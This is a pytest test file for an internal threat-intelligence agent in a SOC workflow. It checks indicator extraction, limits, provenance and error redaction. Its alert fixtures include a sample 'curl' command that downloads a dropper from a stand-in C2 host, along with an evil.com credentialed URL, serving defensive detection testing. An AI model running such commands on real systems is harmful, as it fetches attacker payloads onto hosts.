"""Tests for Phase 1, Step 4: Internal-only Threat Intelligence Specialist Agent."""

import socket
from datetime import timezone
from unittest.mock import MagicMock

import pytest
from pydantic import ValidationError

from app.agents.soc_investigation import SOCInvestigationAgent
from app.agents.supervisor import Supervisor
from app.agents.threat_intelligence import ThreatIntelligenceAgent
from app.config import Settings
from app.graph.state import create_initial_state
from app.graph.workflow import build_workflow
from app.schemas import (
    AlertPayload,
    EvidenceItem,
    IndicatorEnrichment,
    IndicatorType,
    InvestigationResult,
    LookupStatus,
    ReputationVerdict,
    SeverityLevel,
    ThreatIntelResult,
    TrustedUserContext,
    UserRole,
    WorkflowAction,
    WorkflowStatus,
)
from app.services.llm_service import LLMService
from app.tools.threat_intel_tools import (
    MAX_CANDIDATES_COLLECTED,
    _collect_nested_strings,
    _extract_candidates_from_text,
    _ScanBudget,
    extract_indicators_from_alert,
    find_indicator_provenance,
)


def _make_analyst_context() -> TrustedUserContext:
    return TrustedUserContext(
        user_id="usr-ti-1",
        role=UserRole.SOC_ANALYST,
        tenant_id="tenant-1",
    )


def test_internal_indicator_extraction_patterns_and_provenance(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Extracts IP/domain/URL/hashes across all alert fields without outbound network calls."""
    monkeypatch.setattr(
        socket,
        "create_connection",
        lambda *_a, **_kw: (_ for _ in ()).throw(AssertionError("Network call attempted!")),
    )

    agent = ThreatIntelligenceAgent()
    alert = AlertPayload(
        alert_id="ALT-800",
        title="Suspicious Download and C2",
        description="Beacon to c2.EXAMPLE.com and hash D41D8CD98F00B204E9800998ECF8427E observed.",
        severity=SeverityLevel.HIGH,
        source_ip="10.0.0.15",
        destination_ip="93.184.216.34",
        command_line="curl https://C2.Example.Com/dropper.bin -o /tmp/d.bin",
        indicators=[
            "93.184.216.34",  # Duplicate of destination_ip
            "c2.EXAMPLE.com.",
            "https://c2.example.com/dropper.bin",
            "d41d8cd98f00b204e9800998ecf8427e",  # MD5 (lowercase vs uppercase in description)
            "da39a3ee5e6b4b0d3255bfef95601890afd80709",  # SHA1
        ],
        evidence=[
            EvidenceItem(
                evidence_id="ev-net-1",
                summary="Outbound connection to 93.184.216.34",
                raw_data={
                    "sha256": "E3B0C44298FC1C149AFBF4C8996FB92427AE41E4649B934CA495991B7852B855",
                    "url": "https://c2.example.com/dropper.bin",
                },
            ),
            EvidenceItem(
                evidence_id=None,  # Unindexed evidence must NOT produce fabricated IDs
                summary="Secondary host relay.example.org observed",
            ),
        ],
    )
    ctx = _make_analyst_context()
    state = create_initial_state(
        request_id="req-800",
        user_context=ctx,
        requested_actions=[WorkflowAction.THREAT_INTELLIGENCE],
        alert=alert,
    )
    update = agent.enrich(state)
    result = update["threat_intelligence"]

    # 8 unique indicators: 10.0.0.15, 93.184.216.34, c2.example.com, url, md5, sha1, sha256, relay.example.org
    assert len(result.indicators) == 8
    assert result.sources == ["internal_alert_context"]
    assert result.unavailable_sources == ["external_threat_intel_providers"]

    for item in result.indicators:
        assert item.lookup_status == LookupStatus.INTERNAL_ONLY
        assert item.reputation == ReputationVerdict.UNAVAILABLE
        assert item.threat_classification is None
        assert item.retrieved_at.tzinfo == timezone.utc
        assert item.supporting_details["internal_analysis_completed"] is True
        assert item.supporting_details["external_reputation_status"] == "unavailable"
        assert item.supporting_details["externally_verified"] is False
        assert item.supporting_details["observed_in_alert"] is True

    src_ip = next(i for i in result.indicators if i.indicator == "10.0.0.15")
    dst_ip = next(i for i in result.indicators if i.indicator == "93.184.216.34")
    url_item = next(i for i in result.indicators if i.indicator_type == IndicatorType.URL)
    domain_item = next(i for i in result.indicators if i.indicator == "c2.example.com")
    md5_item = next(i for i in result.indicators if i.indicator_type == IndicatorType.HASH_MD5)
    sha256_item = next(i for i in result.indicators if i.indicator_type == IndicatorType.HASH_SHA256)
    relay_item = next(i for i in result.indicators if i.indicator == "relay.example.org")

    assert src_ip.supporting_details["ip_scope"] == "private"
    assert dst_ip.supporting_details["ip_scope"] == "public_routable"
    assert "ev-net-1" in dst_ip.supporting_details["evidence_references"]
    assert "command_line" in url_item.supporting_details["observed_fields"]
    assert "evidence" in url_item.supporting_details["observed_fields"]
    assert "description" in domain_item.supporting_details["observed_fields"]
    assert "description" in md5_item.supporting_details["observed_fields"]
    assert "ev-net-1" in sha256_item.supporting_details["evidence_references"]
    assert relay_item.supporting_details["evidence_references"] == []
    assert any("Contextual observation:" in p for p in url_item.supporting_details["contextual_observations"])
    assert state["user_context"] == ctx


def test_internal_threat_intel_invalid_missing_and_25_indicator_limit() -> None:
    """Invalid IOCs are skipped safely without leaking raw text, and unique IOCs cap at 25."""
    agent = ThreatIntelligenceAgent()

    # Missing alert
    missing = agent.enrich({"request_id": "req-missing", "alert": None})
    assert missing["errors"][0].error_type == "MissingInput"

    # Invalid explicit indicators without leaking raw alert content
    bad_alert = AlertPayload(
        alert_id="ALT-801",
        title="Malformed IOC Alert",
        description="Plain English words should not become indicators.",
        severity=SeverityLevel.LOW,
        command_line="powershell.exe -NoProfile -File script.ps1",
        indicators=["not-an-ioc", "https://user:pass@evil.com/a"],
    )
    bad_state = create_initial_state(
        request_id="req-801",
        user_context=_make_analyst_context(),
        requested_actions=[WorkflowAction.THREAT_INTELLIGENCE],
        alert=bad_alert,
    )
    bad_update = agent.enrich(bad_state)
    bad_res = bad_update["threat_intelligence"]
    assert bad_res.indicators == []
    assert len(bad_update["warnings"]) == 1
    assert "2 unsupported or invalid" in bad_update["warnings"][0]
    assert "https://user:pass@evil.com/a" not in bad_update["warnings"][0]

    # 25-indicator cap
    many_ips = [f"203.0.113.{i}" for i in range(1, 35)]
    cap_alert = AlertPayload(
        alert_id="ALT-802",
        title="Many IPs",
        severity=SeverityLevel.MEDIUM,
        indicators=many_ips,
    )
    cap_state = create_initial_state(
        request_id="req-802",
        user_context=_make_analyst_context(),
        requested_actions=[WorkflowAction.THREAT_INTELLIGENCE],
        alert=cap_alert,
    )
    cap_update = agent.enrich(cap_state)
    assert len(cap_update["threat_intelligence"].indicators) == 25
    assert any("maximum of 25" in w for w in cap_update["warnings"])


def test_parallel_graph_integration_soc_investigation_and_internal_threat_intel() -> None:
    """StateGraph executes SOCInvestigationAgent and internal ThreatIntelligenceAgent in parallel."""
    mocked_inv = InvestigationResult(
        alert_id="ALT-803",
        summary="Outbound connection to public IP observed.",
        original_severity=SeverityLevel.HIGH,
        recommended_severity=SeverityLevel.HIGH,
    )
    mock_structured = MagicMock()
    mock_structured.invoke.return_value = mocked_inv
    mock_model = MagicMock()
    mock_model.with_structured_output.return_value = mock_structured
    llm_svc = LLMService(settings=Settings(_env_file=None), chat_model=mock_model)

    graph = build_workflow(
        supervisor=Supervisor(llm_service=None),
        soc_investigation_agent=SOCInvestigationAgent(llm_service=llm_svc),
        threat_intelligence_agent=ThreatIntelligenceAgent(),
    )

    ctx = _make_analyst_context()
    state = create_initial_state(
        request_id="req-803",
        user_context=ctx,
        requested_actions=[WorkflowAction.INVESTIGATE, WorkflowAction.THREAT_INTELLIGENCE],
        alert=AlertPayload(
            alert_id="ALT-803",
            title="Outbound Connection",
            severity=SeverityLevel.HIGH,
            destination_ip="93.184.216.34",
        ),
    )
    result = graph.invoke(state)

    assert result["status"] == WorkflowStatus.COMPLETED
    assert set(result["executed_agents"]) == {"soc_investigation", "threat_intelligence"}
    assert result["investigation"].alert_id == "ALT-803"
    ti_res = result["threat_intelligence"]
    assert ti_res is not None
    assert ti_res.indicators[0].lookup_status == LookupStatus.INTERNAL_ONLY
    assert ti_res.indicators[0].reputation == ReputationVerdict.UNAVAILABLE
    assert result["user_context"] == ctx


def test_strict_25_indicator_limit_and_zero_negative_bounds() -> None:
    """Callers cannot bypass the 25-indicator cap via max_indicators or ThreatIntelResult."""
    many_ips = [f"203.0.113.{i}" for i in range(1, 35)]
    alert = AlertPayload(
        alert_id="ALT-810",
        title="Bulk IPs",
        severity=SeverityLevel.MEDIUM,
        indicators=many_ips,
    )

    extracted, notes = extract_indicators_from_alert(alert, max_indicators=100)
    assert len(extracted) == 25
    assert any("maximum of 25" in n for n in notes)

    for zero_or_neg in (0, -5, True, False):
        empty_res, empty_notes = extract_indicators_from_alert(alert, max_indicators=zero_or_neg)
        assert empty_res == []
        assert len(empty_notes) == 1

    # Valid positive integer limit respected
    pos_res, _ = extract_indicators_from_alert(alert, max_indicators=3)
    assert len(pos_res) == 3

    # Schema-level ThreatIntelResult also rejects > 25 indicators
    enrichment_items = [
        IndicatorEnrichment(
            indicator=f"203.0.113.{i}",
            indicator_type=IndicatorType.IP,
            source="internal_alert_context",
            lookup_status=LookupStatus.INTERNAL_ONLY,
        )
        for i in range(1, 27)
    ]
    with pytest.raises(ValidationError):
        ThreatIntelResult(indicators=enrichment_items)


def test_aggregate_scanning_limits_on_large_nested_evidence() -> None:
    """Large nested evidence structures hit aggregate scan bounds safely with a truncation note."""
    # 10 EvidenceItems each containing 30 non-indicator strings = 300 strings (> MAX_STRINGS_EXAMINED=200)
    large_evidence = [
        EvidenceItem(
            evidence_id=f"ev-{i}",
            raw_data={"lines": [f"benign log line {i}-{j}" for j in range(30)]},
        )
        for i in range(10)
    ]
    alert = AlertPayload(
        alert_id="ALT-811",
        title="Large Nested Evidence",
        severity=SeverityLevel.MEDIUM,
        evidence=large_evidence,
    )
    extracted, notes = extract_indicators_from_alert(alert)
    assert len(extracted) <= 25
    assert any("truncated at aggregate processing bounds" in n for n in notes)


def test_evidence_id_validation_and_indicator_matching() -> None:
    """Only valid, indicator-matching evidence IDs appear in provenance and recommendations."""
    alert = AlertPayload(
        alert_id="ALT-812",
        title="Evidence ID Validation",
        severity=SeverityLevel.HIGH,
        evidence=[
            EvidenceItem(evidence_id="ev-valid-1", summary="Observed 93.184.216.34"),
            {"evidence_id": "  ev-valid-2  ", "summary": "Also saw 93.184.216.34"},
            {"evidence_id": "   ", "summary": "Blank ID with 93.184.216.34"},
            {"evidence_id": "e" * 129, "summary": "Oversized ID with 93.184.216.34"},
            {"evidence_id": "ev-other-ioc", "summary": "Unrelated domain other.example.com"},
        ],
    )
    state = create_initial_state(
        request_id="req-812",
        user_context=_make_analyst_context(),
        requested_actions=[WorkflowAction.THREAT_INTELLIGENCE],
        alert=alert,
    )
    res = ThreatIntelligenceAgent().enrich(state)["threat_intelligence"]

    ip_item = next(i for i in res.indicators if i.indicator == "93.184.216.34")
    domain_item = next(i for i in res.indicators if i.indicator == "other.example.com")

    assert ip_item.supporting_details["evidence_references"] == ["ev-valid-1", "ev-valid-2"]
    assert "ev-other-ioc" not in ip_item.supporting_details["evidence_references"]
    assert all(
        "ev-other-ioc" not in act and ("e" * 129) not in act
        for act in ip_item.recommended_actions
    )
    assert domain_item.supporting_details["evidence_references"] == ["ev-other-ioc"]


def test_bracketed_ipv6_url_extraction_and_generic_schema_errors() -> None:
    """Bracketed IPv6 URLs extract completely and validation errors never disclose raw inputs."""
    alert = AlertPayload(
        alert_id="ALT-813",
        title="IPv6 URL Extraction",
        description=(
            "Observed https://[2001:db8::1]/beacon/stage2 and "
            "http://192.0.2.10:8080/login and https://c2.example.org/payload"
        ),
        severity=SeverityLevel.HIGH,
    )
    extracted, _ = extract_indicators_from_alert(alert)
    urls = [val for val, itype in extracted if itype == IndicatorType.URL]
    assert "https://[2001:db8::1]/beacon/stage2" in urls
    assert "http://192.0.2.10:8080/login" in urls
    assert "https://c2.example.org/payload" in urls

    # Validation errors must NOT echo submitted raw untrusted values
    for bad_val, bad_type in (
        ("999.888.777.666", IndicatorType.IP),
        ("secret-internal-host", IndicatorType.DOMAIN),
        ("https://secret-internal.example.com:99999/token", IndicatorType.URL),
    ):
        with pytest.raises(ValidationError) as exc_info:
            IndicatorEnrichment(
                indicator=bad_val,
                indicator_type=bad_type,
                source="internal_alert_context",
                lookup_status=LookupStatus.INTERNAL_ONLY,
            )
        assert bad_val not in str(exc_info.value)


def test_provenance_budget_exhaustion_and_truncation_reporting() -> None:
    """find_indicator_provenance and ThreatIntelligenceAgent bound evidence scanning and report truncation."""
    # 10 EvidenceItems with 25 strings each = 250 strings (> MAX_STRINGS_EXAMINED=200)
    large_ev = [
        EvidenceItem(
            evidence_id=f"ev-{i}",
            summary=f"Summary {i}",
            raw_data={"entries": [f"entry-{i}-{j}" for j in range(25)]},
        )
        for i in range(10)
    ]
    alert = AlertPayload(
        alert_id="ALT-820",
        title="Large Provenance Alert",
        severity=SeverityLevel.MEDIUM,
        source_ip="93.184.216.34",
        evidence=large_ev,
    )

    budget = _ScanBudget()
    fields, refs, truncated = find_indicator_provenance(
        "93.184.216.34", IndicatorType.IP, alert, budget=budget
    )
    assert "source_ip" in fields
    assert refs == []
    assert truncated is True

    state = create_initial_state(
        request_id="req-820",
        user_context=_make_analyst_context(),
        requested_actions=[WorkflowAction.THREAT_INTELLIGENCE],
        alert=alert,
    )
    update = ThreatIntelligenceAgent().enrich(state)
    res = update["threat_intelligence"]
    assert res.indicators[0].supporting_details["provenance_truncated"] is True
    assert any("Provenance scanning" in lim for lim in res.indicators[0].limitations)
    assert any("Provenance scanning across alert evidence was truncated" in w for w in update["warnings"])


def test_candidate_collection_early_stop_and_explicit_priority() -> None:
    """Regex candidate collection stops early at MAX_CANDIDATES_COLLECTED and explicit IOCs take priority."""
    text_with_many_ips = " ".join(f"203.0.113.{i % 250 + 1}" for i in range(250))
    budget = _ScanBudget()
    cands = _extract_candidates_from_text(text_with_many_ips, budget=budget)
    assert len(cands) == MAX_CANDIDATES_COLLECTED
    assert budget.truncated is True

    # 25 explicit indicators must take all 25 slots ahead of description indicators
    explicit_25 = [f"198.51.100.{i}" for i in range(1, 26)]
    alert = AlertPayload(
        alert_id="ALT-821",
        title="Explicit Priority",
        description="Should not displace explicit IOCs: https://ignored-by-cap.example.com/a",
        severity=SeverityLevel.MEDIUM,
        indicators=explicit_25,
    )
    extracted, notes = extract_indicators_from_alert(alert)
    assert len(extracted) == 25
    assert all(itype == IndicatorType.IP for _, itype in extracted)
    assert "https://ignored-by-cap.example.com/a" not in [v for v, _ in extracted]
    assert any("maximum of 25" in n for n in notes)


def test_ipv6_url_variants_punctuation_invalid_and_standalone_ipv6() -> None:
    """Extracts IPv6 URLs with ports/queries/punctuation, skips invalid IPv6 URLs, and extracts standalone IPv6."""
    alert = AlertPayload(
        alert_id="ALT-822",
        title="IPv6 URL Variants",
        description=(
            "Observed https://[2001:db8::1]/beacon/stage2, "
            "https://[2001:db8::1]:8443/api, "
            "https://[2001:db8::1]/search?q=1&b=2, "
            "and trailing sentence https://[2001:db8::1]/path. "
            "Invalid https://[2001:db8::zzz]/path should be ignored. "
            "Standalone host 2001:db8::2 also contacted."
        ),
        severity=SeverityLevel.HIGH,
    )
    extracted, _ = extract_indicators_from_alert(alert)
    urls = [v for v, t in extracted if t == IndicatorType.URL]
    ips = [v for v, t in extracted if t == IndicatorType.IP]

    assert "https://[2001:db8::1]/beacon/stage2" in urls
    assert "https://[2001:db8::1]:8443/api" in urls
    assert "https://[2001:db8::1]/search?q=1&b=2" in urls
    assert "https://[2001:db8::1]/path" in urls
    assert "https://[2001:db8::zzz]/path" not in urls
    assert "2001:db8::2" in ips


def test_streaming_nested_traversal_single_budget_charge_and_explicit_budget() -> None:
    """Nested traversal is streaming, budgets charge once per scanned string, and duplicates save budget."""
    import inspect
    from collections.abc import Iterator

    assert inspect.isgeneratorfunction(_collect_nested_strings)
    budget = _ScanBudget()
    nested = {"a": ["first", "second"], "b": {"c": "third"}}
    stream = _collect_nested_strings(nested, budget=budget)
    assert isinstance(stream, Iterator)
    assert next(stream) == "first"
    # Streaming has not yet charged strings_examined (only charged when actually scanned)
    assert budget.strings_examined == 0
    # Exhausting budget stops subsequent iteration immediately
    budget.truncated = True
    assert list(stream) == []

    # String and character budgets are charged once per scanned string in _extract_candidates_from_text
    scan_budget = _ScanBudget()
    _extract_candidates_from_text("hello world", budget=scan_budget)
    assert scan_budget.strings_examined == 1
    assert scan_budget.chars_scanned == len("hello world")

    # Candidate exhaustion stops subsequent regex passes (no domains/hashes collected after 200 URLs)
    url_budget = _ScanBudget()
    many_urls = " ".join(f"https://u{i}.example.com/p" for i in range(205))
    text_with_trailing_domain = f"{many_urls} trailing-domain.example.org 203.0.113.77"
    cands = _extract_candidates_from_text(text_with_trailing_domain, budget=url_budget)
    assert len(cands) == MAX_CANDIDATES_COLLECTED
    assert url_budget.truncated is True
    assert "trailing-domain.example.org" not in cands
    assert "203.0.113.77" not in cands

    # Explicit indicators consume candidate budget, while duplicates do NOT consume extra budget
    explicit_budget = _ScanBudget()
    dup_alert = AlertPayload(
        alert_id="ALT-823",
        title="Explicit Budget & Dedup",
        severity=SeverityLevel.LOW,
        source_ip="203.0.113.10",
        destination_ip="203.0.113.10",
        indicators=["203.0.113.10", "203.0.113.11", "203.0.113.11"],
    )
    res, _ = extract_indicators_from_alert(dup_alert, budget=explicit_budget)
    assert len(res) == 2
    assert explicit_budget.candidates_collected == 2

    # Reaching the 25-indicator output limit does not consume a 26th candidate-budget slot
    cap_budget = _ScanBudget()
    alert_30 = AlertPayload(
        alert_id="ALT-824",
        title="Cap Budget Check",
        severity=SeverityLevel.LOW,
        indicators=[f"203.0.113.{i}" for i in range(1, 31)],
    )
    cap_res, _ = extract_indicators_from_alert(alert_30, budget=cap_budget)
    assert len(cap_res) == 25
    assert cap_budget.candidates_collected == 25
